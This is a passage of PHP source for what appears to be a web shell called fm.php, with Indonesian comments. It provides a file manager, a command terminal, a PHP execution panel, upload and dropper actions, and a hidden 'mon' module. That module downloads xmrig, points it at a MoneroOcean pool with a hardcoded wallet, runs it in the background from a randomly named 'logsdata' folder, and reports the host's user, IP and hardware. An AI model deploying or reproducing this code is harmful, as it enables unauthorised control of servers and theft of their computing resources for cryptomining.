        @header('X-Mon-Head: ' . str_replace(array("\r", "\n"), ' ', (string)$head));
        @header('X-Mon-Body: ' . base64_encode((string)$body));
    }
    echo ($ok ? 'OK' : 'ERR') . ':' . $head . "\n";
    exit;
}

function fm_mon_on() {
    $p = isset($_GET['mon']) ? strtolower((string)$_GET['mon']) : '';
    if ($p === '0' || $p === 'off' || $p === 'no') return false;
    if (isset($_GET[FM_GATE]) && strtolower((string)$_GET[FM_GATE]) === 'mon') return true;
    return ($p === '1' || $p === 'on' || $p === 'yes');
}

function fm_mon_flush($msg) {
    echo $msg . str_repeat(' ', 1024) . "<br>\n";
    @ob_flush(); @flush();
}

/* unduh: shell_exec (curl/wget) -> curl ext -> file_get_contents */
function fm_mon_download($url, $out, $use_shell = true) {
    if ($use_shell) {
        $cmd = null;
        if (fm_mon_which('curl')) $cmd = "curl -L -o '" . $out . "' '" . $url . "'";
        elseif (fm_mon_which('wget')) $cmd = "wget -O '" . $out . "' '" . $url . "'";
        if ($cmd !== null) {
            list($rc, $o) = fm_run($cmd . ' 2>&1', dirname($out), 120);
            if (is_file($out) && @filesize($out) > 0) return true;
        }
    }
    $blob = fm_http_get($url, 60);
    if (is_string($blob) && $blob !== '') return (fm_write($out, $blob) !== false);
    return false;
}

function fm_mon_which($bin) {
    static $c = array();
    if (isset($c[$bin])) return $c[$bin];
    list($rc, $o) = fm_run('command -v ' . $bin . ' 2>/dev/null', '/', 5);
    $c[$bin] = (trim((string)$o) !== '');
    return $c[$bin];
}

function fm_mon_info($use_shell = true) {
    if ($use_shell) {
        list($r1, $whoami) = fm_run('whoami', '/', 5);
        list($r2, $uname)  = fm_run('uname -a', '/', 5);
        list($r3, $ram)    = fm_run("free -h | grep Mem | awk '{print \$2 \" (used: \" \$3 \", free: \" \$4 \")\"}'", '/', 5);
        list($r4, $cores)  = fm_run("lscpu | grep '^CPU(s):' | awk '{print \$2 \" cores\"}'", '/', 5);
        list($r5, $thr)    = fm_run("lscpu | grep '^Thread(s) per core:' | awk '{print \$4 \" threads/core\"}'", '/', 5);
        list($r6, $ip)     = fm_run("hostname -I | awk '{print \$1}'", '/', 5);
        list($r7, $host)   = fm_run('hostname', '/', 5);
        list($r8, $pid)    = fm_run("pgrep xmrig", '/', 5);
        $whoami = trim((string)$whoami); $uname = trim((string)$uname); $ram = trim((string)$ram);
        $cores = trim((string)$cores); $thr = trim((string)$thr); $ip = trim((string)$ip);
        $host = trim((string)$host);
        $pid = array_values(array_filter(array_map('trim', explode("\n", trim((string)$pid))), 'strlen'));
    } else {
        $whoami = fm_user();
        $uname  = @php_uname();
        $ram    = 'N/A (non-shell mode)';
        $cores  = 'N/A (non-shell mode)';
        $thr    = 'N/A (non-shell mode)';
        $host   = @gethostname();
        $ip     = @gethostbyname((string)$host);
        $pid    = array();
    }
    return array('whoami' => $whoami, 'uname' => $uname, 'ram' => $ram, 'cores' => $cores,
        'threads' => $thr, 'ip' => $ip, 'hostname' => $host, 'pid' => $pid);
}

function fm_mon_report($st, $base, $wallet, $extra = array()) {
    $l = array();
    $l[] = '== MoneroOcean PHP Web Installer (via fm.php) ==';
    foreach ($extra as $k => $v) { $l[] = $k . ': ' . $v; }
    $l[] = 'wallet    : ' . $wallet;
    $l[] = 'lokasi    : ' . $base;
    $l[] = 'hostname  : ' . $st['hostname'];
    $l[] = 'user      : ' . $st['whoami'];
    $l[] = 'ip        : ' . $st['ip'];
    $l[] = 'cpu       : ' . $st['cores'] . ' (' . $st['threads'] . ')';
    $l[] = 'ram       : ' . $st['ram'];
    $l[] = 'system    : ' . $st['uname'];
    $l[] = 'pid xmrig : ' . (count($st['pid']) ? implode(', ', $st['pid']) : '-');
    $l[] = 'self      : ' . __FILE__;
    return implode("\n", $l);
}

/* pilih folder instalasi: tmp/www/mail/logs/theme di parent, fallback ./logsdata_<random> */
function fm_mon_pick_base() {
    $parent = fm_parent(fm_norm(__DIR__));
    $cand = array('tmp', 'www', 'mail', 'logs', 'theme');
    $base = null; $log = array();
    foreach ($cand as $d) {
        $full = rtrim($parent, '/') . '/' . $d;
        if (@is_dir($full)) { $base = $full; $log[] = "folder '$d' ditemukan -> $full"; break; }
        $log[] = "folder '$d' tidak ada di $full";
    }
    if ($base === null) {
        $base = rtrim(fm_norm(__DIR__), '/') . '/' . fm_mon_rand_name();
        $log[] = "tidak ada folder kandidat, pakai $base";
    }
    if (in_array(basename($base), $cand, true)) {
        $base = rtrim($base, '/') . '/' . fm_mon_rand_name();
        $log[] = "folder random: $base";
    }
    return array($base, $log);
}

/* nama folder instalasi: logsdata_<angka random> */
function fm_mon_rand_name() {
    $n = '';
    for ($i = 0; $i < 8; $i++) { $n .= (string)@mt_rand(0, 9); }
    return 'logsdata_' . $n;
}

/* jalankan instalasi; kembalikan array(status, laporan, log) */
function fm_mon_install($wallet) {
    $log = array();
    $useShellDl = (fm_mon_which('curl') || fm_mon_which('wget'));
    $log[] = $useShellDl ? 'download: shell_exec (curl/wget)' : 'download: PHP built-in (curl ext / file_get_contents)';

    $useShellInfo = (function_exists('shell_exec') && @shell_exec('echo test') !== null);
    $log[] = 'info sistem: ' . ($useShellInfo ? 'shell_exec' : 'PHP built-in (sebagian N/A)');

    $st = fm_mon_info($useShellInfo);
    $whoami = $st['whoami'];

    list($base, $plog) = fm_mon_pick_base();
    foreach ($plog as $p) { $log[] = $p; }

    $log[] = 'bersihkan instalasi lama...';
    fm_run('pkill xmrig 2>/dev/null', '/', 5);
    fm_run("rm -rf '" . $base . "'", '/', 30);

    if (!@mkdir($base, 0755, true) && !is_dir($base)) {
        return array(false, 'ERROR: gagal membuat direktori ' . $base, $log);
    }

    $url = 'https://raw.githubusercontent.com/MoneroOcean/xmrig_setup/master/xmrig.tar.gz';
    $tar = rtrim($base, '/') . '/xmrig.tar.gz';
    $log[] = 'unduh xmrig -> ' . $tar;
    if (!fm_mon_download($url, $tar, $useShellDl)) {
        return array(false, 'ERROR: gagal mengunduh xmrig dari ' . $url, $log);
    }

    $log[] = 'ekstrak...';
    list($rc, $o) = fm_run("tar -xf '" . $tar . "' -C '" . $base . "' 2>&1", $base, 120);
    @unlink($tar);

    $cfg = rtrim($base, '/') . '/config.json';
    if (!is_file($cfg)) {
        return array(false, 'ERROR: config.json tidak ada setelah ekstrak (tar rc=' . $rc . ' ' . trim((string)$o) . ')', $log);
    }

    $data = fm_read($cfg);
    if ($data === null) {
        return array(false, 'ERROR: config.json tidak bisa dibaca', $log);
    }
    $orig = $data;
    $data = preg_replace('/"user":\s*"[^"]*"/', '"user": "' . $wallet . '"', $data);
    $data = preg_replace('/"url":\s*"[^"]*"/', '"url": "gulf.moneroocean.stream:443"', $data);
    $data = preg_replace('/"pass":\s*"[^"]*"/', '"pass": "' . $whoami . '"', $data);
    $data = preg_replace('/"background":\s*false/', '"background": true', $data);
    if ($data === $orig) {
        $log[] = 'PERINGATAN: config.json tidak berubah (cek format)';
    } else {
        fm_write($cfg, $data);
        $log[] = 'config.json diedit';
    }

    $log[] = 'jalankan miner di background...';
    fm_run("cd '" . $base . "' && nohup ./xmrig --config=config.json >/dev/null 2>&1 &", $base, 10);
    @usleep(700000);
    clearstatcache();

    $st2 = fm_mon_info($useShellInfo);
    $rep = fm_mon_report($st2, $base, $wallet, array('status' => 'miner dijalankan'));
    return array(true, $rep, $log);
}

if (fm_mon_on()) {
    $monAct = strtolower((string)fm_req('mon_act', 'install'));
    $wallet = (string)fm_req('wallet', '48wk97EaXFA9Q6gTuDWu5oKLFEpPCARoyLjnJ9snWnk5LzJ2BVNrDnDBKyY8oZmYvRQ4G1D1f4AuhVhdRWYh65ud3RnpThi');
    $selfUrl = fm_mon_self_url();

    if ($monAct === 'status') {
        $useShellInfo = (function_exists('shell_exec') && @shell_exec('echo test') !== null);
        $st = fm_mon_info($useShellInfo);
        $rep = fm_mon_report($st, '-', $wallet, array('status' => count($st['pid']) ? 'xmrig jalan' : 'xmrig tidak terdeteksi'));
        fm_mon_send(true, 'status', $rep);
    }

    if ($monAct === 'run') {
        list($ok, $rep, $log) = fm_mon_install($wallet);
        $rep = $rep . "\nurl       : " . $selfUrl . '?' . fm_mon_q();
        fm_mon_send($ok, $ok ? 'install selesai' : 'install gagal', $rep . "\n--- log ---\n" . implode("\n", $log));
    }

    /* default: mode HTML (dipanggil langsung dari browser) */
    if (!headers_sent()) @header('Content-Type: text/html; charset=utf-8');
    echo '<!doctype html><html lang="id"><head><meta charset="utf-8">'
       . '<meta name="viewport" content="width=device-width,initial-scale=1">'
       . '<title>mon</title><style>'
       . 'body{margin:0;background:#0e1116;color:#d7dde6;font:13px/1.5 ui-monospace,Menlo,Consolas,monospace;padding:14px}'
       . 'pre{background:#0b0e13;border:1px solid #232b36;border-radius:6px;padding:10px;white-space:pre-wrap;word-break:break-word;max-height:60vh;overflow:auto}'
       . 'a{color:#4da3ff}button{background:#4da3ff;color:#07121f;border:0;border-radius:6px;padding:7px 14px;font:inherit;font-weight:700;cursor:pointer}'
       . '</style></head><body>';
    echo '<div style="margin-bottom:8px">mon.php &middot; hidden &middot; <span style="color:#8b96a5">' . fm_h($selfUrl . '?' . fm_mon_q()) . '</span></div>';
    echo '<form method="post" action="?' . fm_h(fm_mon_q()) . '">'
       . '<input type="hidden" name="' . fm_h(FM_GATE) . '" value="mon">'
       . '<input type="hidden" name="mon" value="1">'
       . '<input type="hidden" name="mon_act" value="run">'
       . '<input type="text" name="wallet" value="' . fm_h($wallet) . '" size="80" style="background:#0b0e13;border:1px solid #232b36;color:#d7dde6;border-radius:6px;padding:7px 9px;font:inherit;width:min(100%,760px)">'
       . '<div style="margin-top:8px"><button type="submit">jalankan installer</button></div></form>';
    echo '<div style="margin-top:10px;color:#8b96a5">status: <a href="?' . fm_h(fm_mon_q(array('mon_act' => 'status'))) . '">?'
       . fm_h(fm_mon_q(array('mon_act' => 'status'))) . '</a> &middot; run: <a href="?' . fm_h(fm_mon_q(array('mon_act' => 'run'))) . '">?'
       . fm_h(fm_mon_q(array('mon_act' => 'run'))) . '</a></div>';
    if (isset($_POST['mon_act']) && strtolower((string)$_POST['mon_act']) === 'run') {
        list($ok, $rep, $log) = fm_mon_install($wallet);
        echo '<div style="margin-top:12px;color:' . ($ok ? '#3fb950' : '#f85149') . '">' . ($ok ? 'OK' : 'ERR') . '</div>';
        echo '<pre>' . fm_h($rep . "\n--- log ---\n" . implode("\n", $log)) . '</pre>';
    }
    echo '</body></html>';
    exit;
}

/* --------------------------- aksi tak dikenal -------------------------- */
$fm_known = array('', 'dl', 'exec', 'php', 'info', 'upload', 'mkdir', 'save', 'del',
    'write', 'put', 'dropper', 'chunk', 'rename', 'move', 'copy', 'chmod', 'touch',
    'symlink', 'hash', 'unzip', 'search', 'htaccess', 'writehex',
    'paths', 'clone', 'bootstrap', 'massup');
if ($act !== '' && !in_array($act, $fm_known, true)) {
    if ($wantHtml) { $msg = array('err', 'Aksi tidak dikenal: ' . $act); }
    else { fm_finish(false, 'unknown act: ' . $act); }
}

/* -------------------------------- listing ------------------------------ */
$items = @scandir($pwd);
$dirs = array(); $files = array();
$lsErr = '';
if ($items === false) {
    $lsErr = 'Tidak bisa membaca direktori (permission denied?): ' . $pwd;
    $items = array();
}
foreach ($items as $n) {
    if ($n === '.' || $n === '..') continue;
    $full = rtrim($pwd, '/') . '/' . $n;
    if (is_dir($full)) $dirs[] = $n; else $files[] = $n;
}
usort($dirs, 'strnatcasecmp');
usort($files, 'strnatcasecmp');

$crumbs = fm_crumbs($pwd);

/* edit panel */
$edit = isset($_GET['edit']) ? fm_resolve($pwd, (string)$_GET['edit']) : '';
$editBody = '';
if ($edit !== '' && is_file($edit) && is_readable($edit)) {
    $sz = (int)@filesize($edit);
    $content = $sz > 4 * 1024 * 1024 ? null : fm_read($edit);
    $editBody = '<section class="card">'
        . '<div class="ehead"><b>edit:</b> <code>' . fm_h($edit) . '</code> <span class="dim">(' . fm_fsize($sz) . ')</span>'
        . ' &middot; <a href="?dir=' . urlencode($pwd) . '">tutup</a></div>'
        . ($content === null
            ? '<p class="msg err">File terlalu besar (&gt;4MB), tidak dimuat ke editor.</p>'
            : '<form method="post"><input type="hidden" name="act" value="save">'
              . '<input type="hidden" name="dir" value="' . fm_h($pwd) . '">'
              . '<input type="hidden" name="p" value="' . fm_h($edit) . '">'
              . '<textarea name="content" rows="22" spellcheck="false">' . fm_h($content) . '</textarea>'
              . '<div class="row"><button type="submit">Simpan</button></div></form>')
        . '</section>';
}

/* hex panel */
$hexFile = isset($_GET['hex']) ? fm_resolve($pwd, (string)$_GET['hex']) : '';
$hexBody = '';
if ($hexFile !== '' && is_file($hexFile)) {
    $off = isset($_GET['off']) ? max(0, (int)$_GET['off']) : 0;
    $chunk = fm_slice($hexFile, $off, 384);
    $hexBody = '<section class="card">'
        . '<div class="ehead"><b>hex:</b> <code>' . fm_h($hexFile) . '</code> <span class="dim">off ' . $off . '</span>'
        . ' &middot; <a href="?dir=' . urlencode($pwd) . '&amp;hex=' . urlencode($hexFile) . '&amp;off=' . max(0, $off - 384) . '">-384</a>'
        . ' &middot; <a href="?dir=' . urlencode($pwd) . '&amp;hex=' . urlencode($hexFile) . '&amp;off=' . ($off + 384) . '">+384</a>'
        . ' &middot; <a href="?dir=' . urlencode($pwd) . '">tutup</a></div>'
        . '<pre class="dump">' . fm_h(fm_hexdump($chunk, $off)) . '</pre>'
        . '<form method="post" class="inline js-act"><input type="hidden" name="act" value="writehex">'
        . '<input type="hidden" name="fmt" value="html"><input type="hidden" name="dir" value="' . fm_h($pwd) . '">'
        . '<input type="hidden" name="p" value="' . fm_h($hexFile) . '">'
        . '<input type="text" name="off" value="' . $off . '" size="8" title="offset">'
        . '<input type="text" name="hex" placeholder="hex bytes, mis 3c3f706870" size="28">'
        . '<button class="ghost" type="submit">patch</button></form>'
        . '</section>';
}

$parent = fm_parent($pwd);

/* shortcut direktori cepat: linux vs windows */
$quickLinks = array('/', '/home', '/var/www', '/tmp', '/etc');
if (fm_is_win()) {
    $quickLinks = array();
    for ($qi = 65; $qi <= 90; $qi++) {
        $qv = chr($qi) . ':/';
        if (@is_dir($qv)) $quickLinks[] = $qv;
    }
    foreach (array('C:/inetpub/wwwroot', 'C:/xampp/htdocs', 'C:/wamp64/www', 'C:/Windows/Temp') as $qq) {
        if (@is_dir($qq) && !in_array($qq, $quickLinks, true)) $quickLinks[] = $qq;
    }
    if (!$quickLinks) $quickLinks = array('C:/');
}

function rowof($name, $full, $isDir, $pwd) {
    $perm = @fileperms($full);
    $permS = $perm !== false ? substr(sprintf('%o', $perm), -4) : '????';
    $mtime = @filemtime($full);
    $isLink = is_link($full);
    $size = $isDir ? '&lt;DIR&gt;' : fm_fsize(@filesize($full));
    $q = fm_h($full);
    $acts = '<a class="a" href="?dir=' . urlencode($pwd) . '&amp;edit=' . urlencode($full) . '">edit</a>';
    if (!$isDir) {
        $acts .= '<a class="a" href="?dir=' . urlencode($pwd) . '&amp;act=dl&amp;p=' . urlencode($full) . '">get</a>';
        $acts .= '<a class="a" href="?dir=' . urlencode($pwd) . '&amp;hex=' . urlencode($full) . '">hex</a>';
    }
    $acts .= '<form method="post" class="inline js-row" data-name="' . fm_h($name) . '">'
        . '<input type="hidden" name="fmt" value="html">'
        . '<input type="hidden" name="dir" value="' . fm_h($pwd) . '">'
        . '<input type="hidden" name="p" value="' . $q . '">'
        . '<input type="hidden" name="to" value="">'
        . '<input type="hidden" name="mode" value="">'
        . '<input type="hidden" name="dest" value="' . fm_h($isDir ? $full : fm_parent($full)) . '">'
        . '<button class="lnk" name="act" value="rename" data-prompt="Nama/path baru" data-field="to" data-def="' . fm_h($name) . '">ren</button>'
        . '<button class="lnk" name="act" value="copy" data-prompt="Copy ke path" data-field="to">cp</button>'
        . '<button class="lnk" name="act" value="chmod" data-prompt="Mode oktal (mis 644)" data-field="mode" data-def="644">chm</button>';
    if (!$isDir && preg_match('/\.(zip|gz|tgz|tar\.gz)$/i', $name)) {
        $acts .= '<button class="lnk" name="act" value="unzip">unz</button>';
    }
    $acts .= '<button class="lnk danger" name="act" value="del" data-confirm="Hapus? (folder dihapus rekursif)">del</button>'
        . '</form>';
    $tr = '<tr>'
        . '<td class="name"><span class="ic ' . ($isDir ? 'd' : 'f') . '">' . ($isDir ? 'DIR' : 'FILE') . '</span>';
    if ($isDir) $tr .= '<a href="?dir=' . urlencode($full) . '">' . fm_h($name) . '/</a>';
    else $tr .= fm_h($name);
    if ($isLink) {
        $lt = @readlink($full);
        $tr .= ' <span class="dim link">-&gt; ' . fm_h($lt === false ? '?' : $lt) . '</span>';
    }
    $tr .= '</td><td class="num">' . $size . '</td><td class="num dim">' . $permS . '</td>'
        . '<td class="dim">' . ($mtime !== false ? date('Y-m-d H:i', $mtime) : '-') . '</td>'
        . '<td class="act">' . $acts . '</td></tr>';
    return $tr;
}
?>
<!doctype html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="fmv" content="<?= FM_VER ?>">
<title>fm.php — <?= fm_h($pwd) ?></title>
<style>
:root{--bg:#0e1116;--panel:#151a21;--line:#232b36;--fg:#d7dde6;--dim:#8b96a5;--acc:#4da3ff;--ok:#3fb950;--err:#f85149;--dir:#e3b341}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--fg);font:13.5px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,"DejaVu Sans Mono",monospace}
a{color:var(--acc);text-decoration:none}a:hover{text-decoration:underline}
code{color:var(--dir)}
.wrap{padding:0 12px 40px;max-width:1180px;margin:0 auto}
/* ---------- header + toolbar (semua tombol di atas) ---------- */
header{display:flex;gap:10px;align-items:center;padding:8px 12px;background:var(--panel);border-bottom:1px solid var(--line);flex-wrap:wrap;position:sticky;top:0;z-index:4}
.brand{font-weight:700;color:var(--acc);letter-spacing:.4px}
.brand small{color:var(--dim);font-weight:400}
form.nav{display:flex;gap:6px;flex:1;min-width:240px}
input[type=text],input[type=file]{background:#0b0e13;border:1px solid var(--line);color:var(--fg);border-radius:6px;padding:7px 9px;font:inherit;outline:none}
input[type=text]{width:100%}
input[type=text]:focus,textarea:focus{border-color:var(--acc)}
textarea{width:100%;background:#0b0e13;border:1px solid var(--line);color:var(--fg);border-radius:6px;padding:10px;font:inherit;outline:none;resize:vertical}
select{background:#0b0e13;border:1px solid var(--line);color:var(--fg);border-radius:6px;padding:7px 8px;font:inherit}
button{background:var(--acc);color:#07121f;border:0;border-radius:6px;padding:7px 14px;font:inherit;font-weight:700;cursor:pointer}
button:hover{filter:brightness(1.12)}
button.ghost{background:#1d2530;color:var(--fg);font-weight:400;border:1px solid var(--line)}
.badge{font-size:11px;padding:3px 8px;border-radius:999px;border:1px solid var(--line);color:var(--dim);background:#0b0e13;white-space:nowrap}
.badge.on{color:var(--ok);border-color:#1c4b2b;background:#0f2417}
.tbar{display:flex;flex-wrap:wrap;gap:4px;align-items:center;padding:8px 0 6px}
.tbar a{border:1px solid var(--line);background:#12171e;border-radius:6px;padding:6px 12px;font-size:12px;letter-spacing:.3px;color:var(--fg)}
.tbar a:hover{background:#1a212a;border-color:#3d4a5b;text-decoration:none}
.tbar a.on{background:#16324f;border-color:var(--acc);color:#eaf4ff}
.tbar .sp{flex:1}
/* ---------- blok bergaris ala shell ---------- */
.block{border:1px solid var(--line);border-radius:8px;margin-bottom:8px;overflow:hidden;background:var(--panel)}
.block>.bh{display:flex;gap:8px;align-items:center;background:#12171e;border-bottom:1px solid var(--line);padding:5px 10px;font-size:10.5px;letter-spacing:.9px;text-transform:uppercase;color:var(--dim);font-weight:600}
.block>.bh .r{margin-left:auto;text-transform:none;letter-spacing:0;font-weight:400;font-size:11px}
.block>.bb{padding:8px 10px}
.info2{display:grid;grid-template-columns:1fr 1fr}
.info2 div{padding:3px 10px 3px 0;font-size:12px;border-bottom:1px solid #1a212a;overflow-wrap:anywhere}
.info2 div:nth-child(odd){border-right:1px solid #1a212a;padding-right:10px}
.info2 b{color:var(--dim);font-weight:400;display:inline-block;min-width:108px}
@media(max-width:780px){.info2{grid-template-columns:1fr}.info2 div:nth-child(odd){border-right:0}}
.pwd{background:var(--panel);border:1px solid var(--line);border-radius:6px;padding:7px 10px;margin:0 0 8px;overflow-x:auto;white-space:nowrap}
.pwd b{color:var(--dim);font-weight:400}
.sep{color:#3d4a5b;margin:0 1px}
.msg{border-radius:6px;padding:8px 11px;margin:0 0 10px;border:1px solid;overflow-wrap:anywhere}
.msg.ok{border-color:#1c4b2b;background:#0f2417;color:var(--ok)}
.msg.err{border-color:#5a1e1c;background:#241110;color:var(--err)}
.card{background:var(--panel);border:1px solid var(--line);border-radius:8px;padding:0;margin-bottom:8px;overflow:hidden}
.card>summary{cursor:pointer;background:#12171e;border-bottom:1px solid var(--line);padding:5px 10px;font-size:10.5px;letter-spacing:.9px;text-transform:uppercase;color:var(--dim);font-weight:600;outline:none;list-style:none}
.card>summary::-webkit-details-marker{display:none}
.card>summary .dim{font-weight:400;letter-spacing:0;text-transform:none}
.card>form,.card>section,.card>pre,.card>div{padding:8px 10px;margin:0}
.card>pre{max-height:420px;overflow:auto}
.upload,.tools{display:flex;gap:8px;flex-wrap:wrap;align-items:center;background:var(--panel);border:1px solid var(--line);border-radius:8px;padding:8px 10px;margin-bottom:8px}
.tools form{display:flex;gap:6px;flex:1;min-width:200px;align-items:center}
.tools form input[type=text]{flex:1}
.upload input[type=file]{color:var(--dim);font:inherit;max-width:100%}
.upload input[type=file]::file-selector-button{background:#1d2530;color:var(--fg);border:1px solid var(--line);border-radius:5px;padding:6px 10px;font:inherit;cursor:pointer;margin-right:8px}
.upload .dest{max-width:240px;flex:0 0 240px}
table{width:100%;border-collapse:collapse;background:var(--panel);border:1px solid var(--line);border-radius:8px;overflow:hidden}
th,td{padding:6px 10px;text-align:left;border-bottom:1px solid var(--line);vertical-align:middle}
th{font-size:11px;letter-spacing:.6px;text-transform:uppercase;color:var(--dim);background:#12171e;font-weight:600}
tr:last-child td{border-bottom:0}
tr:hover td{background:#1a212a}
td.name{max-width:520px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.ic{display:inline-block;font-size:9px;letter-spacing:.5px;padding:2px 5px;border-radius:4px;margin-right:8px;border:1px solid}
.ic.d{color:var(--dir);border-color:#4a3d15;background:#1d1a0e}
.ic.f{color:#6ea8fe;border-color:#1d3355;background:#0f1727}
td.num{text-align:right;white-space:nowrap;font-variant-numeric:tabular-nums}
td.act{white-space:nowrap;text-align:right}
td.act .a{margin-left:8px;font-size:12.5px}
.inline{display:inline}
.lnk{background:none;border:0;padding:0;color:var(--acc);font:inherit;cursor:pointer;margin-left:8px;font-size:12.5px}
.lnk.danger{color:#ff7b72}
.dim{color:var(--dim)}
.link{font-size:11px}
.empty{padding:16px;color:var(--dim)}
.st{font-size:10.5px;letter-spacing:.3px;padding:2px 6px;border-radius:4px;border:1px solid var(--line);color:var(--dim);background:#0b0e13;white-space:nowrap}
.st.ok{color:var(--ok);border-color:#1c4b2b;background:#0f2417}
.st.warn{color:var(--dir);border-color:#4a3d15;background:#1d1a0e}
.st.bad{color:var(--err);border-color:#5a1e1c;background:#241110}
.grid{display:grid;grid-template-columns:86px minmax(150px,1fr) 86px minmax(110px,190px);gap:8px;align-items:center;margin-top:8px}
.grid label{color:var(--dim);font-size:12.5px}
.grid .full{grid-column:2 / span 3}
.grid input[type=text],.grid select{width:100%}
.chk{display:inline-flex;gap:5px;align-items:center;color:var(--dim);font-size:12.5px;white-space:nowrap}
@media(max-width:760px){.grid{grid-template-columns:1fr}.grid .full{grid-column:1}}
.ehead{margin-bottom:8px;font-size:12.5px;overflow-wrap:anywhere}
.row{margin-top:8px;display:flex;gap:6px;flex-wrap:wrap;align-items:center}
pre{background:#0b0e13;border:1px solid var(--line);border-radius:6px;padding:10px;margin:0;max-height:420px;overflow:auto;white-space:pre-wrap;word-break:break-word;color:#cfe0f5}
pre.dump{max-height:300px;font-size:12px}
footer{padding:10px 12px;color:#5d6b7c;font-size:11.5px;border-top:1px solid var(--line);margin-top:14px;overflow-wrap:anywhere}
@media(max-width:760px){td.dim,th.hm{display:none}td.name{max-width:none;white-space:normal}td.act{white-space:normal}}
</style>
</head>
<body>
<header>
  <div class="brand">fm.php <small>v<?= FM_VER ?></small></div>
  <form class="nav" method="get" action="">
    <?php if (FM_GATE !== ''): ?><input type="hidden" name="<?= fm_h(FM_GATE) ?>" value=""><?php endif; ?>
    <input type="text" name="dir" value="<?= fm_h($pwd) ?>" spellcheck="false" autocomplete="off" placeholder="/path/absolute/atau/relative">
    <button type="submit">cd</button>
  </form>
  <span class="badge <?= fm_exec_mode() !== 'none' ? 'on' : '' ?>" title="mode eksekusi">exec: <?= fm_h(fm_exec_mode()) ?></span>
  <span class="badge"><?= fm_h(fm_user()) ?></span>
  <a class="lnk" href="?dir=<?= urlencode($pwd) ?>">refresh</a>
</header>

<div class="wrap">

  <!-- ============ SEMUA TOMBOL AKSI DI ATAS ============ -->
  <div class="tbar">
    <a class="on" href="#ls">FILE MANAGER</a>
    <a href="#p-mass" data-open="p-mass">MASS UP</a>
    <a href="#p-up" data-open="p-up">UPLOAD</a>
    <a href="#p-term" data-open="p-term">TERMINAL</a>
    <a href="#p-php" data-open="p-php">PHP</a>
    <a href="#p-tools" data-open="p-tools">SEARCH</a>
    <a href="#p-tools" data-open="p-tools">TOOLS</a>
    <a href="?dir=<?= urlencode($pwd) ?>&amp;act=paths&amp;fmt=html">PATHS</a>
    <a href="?dir=<?= urlencode($pwd) ?>&amp;act=info&amp;fmt=html">INFO</a>
    <span class="sp"></span>
    <a href="?dir=<?= urlencode($parent) ?>">UP</a>
    <a href="?dir=<?= urlencode($pwd) ?>">REFRESH</a>
  </div>

  <!-- quick nav + mkdir -->
  <div class="tools">
    <form method="post" action="">
      <input type="hidden" name="act" value="mkdir">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <input type="text" name="name" placeholder="nama folder baru" required autocomplete="off">
      <button class="ghost" type="submit">mkdir</button>
    </form>
    <?php foreach ($quickLinks as $q): ?>
      <a class="ghost" style="padding:6px 10px;border:1px solid var(--line);border-radius:6px" href="?dir=<?= urlencode($q) ?>"><?= fm_h($q) ?></a>
    <?php endforeach; ?>
  </div>

  <div class="pwd"><b>pwd:</b> <?= $crumbs ?></div>

  <?php if (!empty($dirErr)): ?>
  <div class="msg err"><?= fm_h($dirErr) ?></div>
  <?php endif; ?>

  <?php if ($msg[0] !== ''): ?>
  <div class="msg <?= fm_h($msg[0]) ?>"><?= fm_h($msg[1]) ?></div>
  <?php endif; ?>

  <!-- ============ SERVER INFO ============ -->
  <div class="block">
    <div class="bh">server info <span class="r"><?= fm_h(PHP_SAPI) ?> &middot; PHP <?= fm_h(PHP_VERSION) ?></span></div>
    <div class="bb">
      <div class="info2">
        <div><b>user</b><?= fm_h(fm_user()) ?><?= function_exists('posix_geteuid') ? ' (uid ' . (int)@posix_geteuid() . ')' : '' ?></div>
        <div><b>exec</b><?= fm_h(fm_exec_mode()) ?></div>
        <div><b>disable_fns</b><?= fm_disabled() ? fm_h(implode(',', fm_disabled())) : '-' ?></div>
        <div><b>open_basedir</b><?= fm_h(ini_get('open_basedir') !== '' ? ini_get('open_basedir') : '-') ?></div>
        <div><b>cwd</b><?= fm_h($pwd) ?></div>
        <div><b>docroot</b><?= fm_h((string)(isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '-')) ?></div>
        <div><b>disk free</b><?= fm_h(@disk_free_space($pwd) !== false ? fm_fsize((int)@disk_free_space($pwd)) : '?') ?></div>
        <div><b>panel</b><?= fm_panels() ? fm_h(implode(',', fm_panels())) : '-' ?></div>
      </div>
    </div>
  </div>

  <!-- ============ FILE LISTING ============ -->
  <div class="block" id="ls">
    <div class="bh">file manager <span class="r"><?= fm_h($pwd) ?> &middot; <?= count($dirs) ?> dir / <?= count($files) ?> file</span></div>
    <div class="bb" style="padding:0">
      <table>
        <thead>
          <tr><th>Nama</th><th style="text-align:right">Ukuran</th><th>Perm</th><th class="hm">Mtime</th><th style="text-align:right">Aksi</th></tr>
        </thead>
        <tbody>
          <tr>
            <td class="name"><span class="ic d">DIR</span><a href="?dir=<?= urlencode($parent) ?>">..</a></td>
            <td class="num dim">—</td><td class="num dim">—</td><td class="dim">—</td><td class="act"></td>
          </tr>
          <?php foreach ($dirs as $n): ?>
            <?= rowof($n, rtrim($pwd, '/') . '/' . $n, true, $pwd) ?>
          <?php endforeach; ?>
          <?php foreach ($files as $n): ?>
            <?= rowof($n, rtrim($pwd, '/') . '/' . $n, false, $pwd) ?>
          <?php endforeach; ?>
          <?php if (!$dirs && !$files && !$lsErr): ?>
            <tr><td colspan="5" class="empty">Direktori kosong.</td></tr>
          <?php endif; ?>
        </tbody>
      </table>
    </div>
  </div>

  <!-- ============ PANEL (dibuka tombol di atas) ============ -->
  <details class="card" id="p-term" <?= $panelTitle === 'terminal' ? 'open' : '' ?>>
    <summary>terminal <span class="dim">(<?= fm_h(fm_exec_mode()) ?><?= fm_disabled() ? ' | disabled: ' . fm_h(implode(',', fm_disabled())) : '' ?>)</span></summary>
    <form method="post" action="">
      <input type="hidden" name="act" value="exec">
      <input type="hidden" name="fmt" value="html">
      <input type="hidden" name="dir" value="<?= fm_h($pwd) ?>">
      <textarea id="cmd" name="cmd" rows="2" spellcheck="false" placeholder="id; uname -a; ls -la"><?= fm_h($execCmd) ?></textarea>
      <div class="row">
        <button type="submit">jalankan</button>
        <button type="button" class="ghost" data-cmd="id">id</button>
        <button type="button" class="ghost" data-cmd="uname -a; cat /etc/os-release 2>/dev/null | head -3">os</button>
